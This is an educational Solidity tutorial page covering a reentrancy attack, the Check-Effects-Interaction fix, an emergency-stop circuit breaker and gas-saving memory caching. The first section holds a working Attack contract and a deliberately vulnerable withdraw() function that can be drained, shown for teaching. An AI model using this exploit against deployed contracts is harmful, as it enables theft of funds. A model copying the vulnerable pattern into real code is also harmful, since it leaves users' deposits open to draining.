<div align="justify">

# Solidity by Examples

## Reentrancy Attack

The below smart contracts demonstrate the Reentrancy Attack Scenario. Here from the Deposit contract, a low-level call is made to the attack contract, and from there the attack contract makes a continuous re-entry to the Deposit contract and drained out the fund.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

contract DepositFunds {
    mapping(address => uint) public balances;

    function deposit() public payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() public {
        uint bal = balances[msg.sender];
        require(bal > 0);

        (bool sent, ) = msg.sender.call{value: bal}("");
        require(sent, "Failed to send Ether");

        balances[msg.sender] = 0;
    }


}

contract Attack {
    DepositFunds public depositFunds;

    constructor(address _depositFundsAddress) {
        depositFunds = DepositFunds(_depositFundsAddress);
    }

    // Fallback is called when DepositFunds sends Ether to this contract.
    fallback() external payable {
        if (address(depositFunds).balance >= 1 ether) {
            depositFunds.withdraw();
        }
    }

    function attack() external payable {
        require(msg.value >= 1 ether);
        depositFunds.deposit{value: 1 ether}();
        depositFunds.withdraw();
    }

}
```

Here we can have a solution for this attack by using Check-Effects-Interaction pattern. In the withdraw(),  just before making the transfer, update the balance of the withdrawer. 

```solidity
function withdraw() public {
      uint bal = balances[msg.sender];
      require(bal > 0);
      balances[msg.sender] = 0;
      (bool sent, ) = msg.sender.call{value: bal}("");
      require(sent, "Failed to send Ether");
}
```

## Circuit Breakers (Emergency Stop)

Circuit breakers stop execution if certain conditions are met, which can be useful when new errors are discovered. For example, most actions may be suspended in a contract if a bug is discovered, and the only action now active is a withdrawal. You can either give certain trusted parties the ability to trigger the circuit breaker or else have programmatic rules that automatically trigger certain breakers when certain conditions are met.

```solidity
//SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

contract ExampleContract {
    
    bool private stopped = false;
    address private owner;

    modifier isAdmin() {
        require(msg.sender == owner);
        _;
    }

    function toggleContractActive() isAdmin public {
        // You can add an additional modifier that restricts stopping 
        // a contract to be based on another action, such as a vote of users
        stopped = !stopped;
    }

    modifier stopInEmergency { if (!stopped) _; }
    modifier onlyInEmergency { if (stopped) _; }

    function deposit() stopInEmergency public {
        // some code
    }

    function withdraw() onlyInEmergency public {
        // some code
    }
}
```

## Memory Caching

The calculation should be done using local variables and only the final result is stored in the state variable. This will eventually use up less gas. The following program demonstrates this fact.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

contract MemoryCaching {
    uint256 number = 1;
    
    function getNumber() public {
        for(uint8 i = 0; i < 100; i++) {
            number += 1;
        }
    }
    
    function justAddIt() public {
        uint256 _number = number;
        
        for(uint8 i = 0; i < 100; i++) {
            _number += 1;
        }
        
        number = _number;
    }
}
```

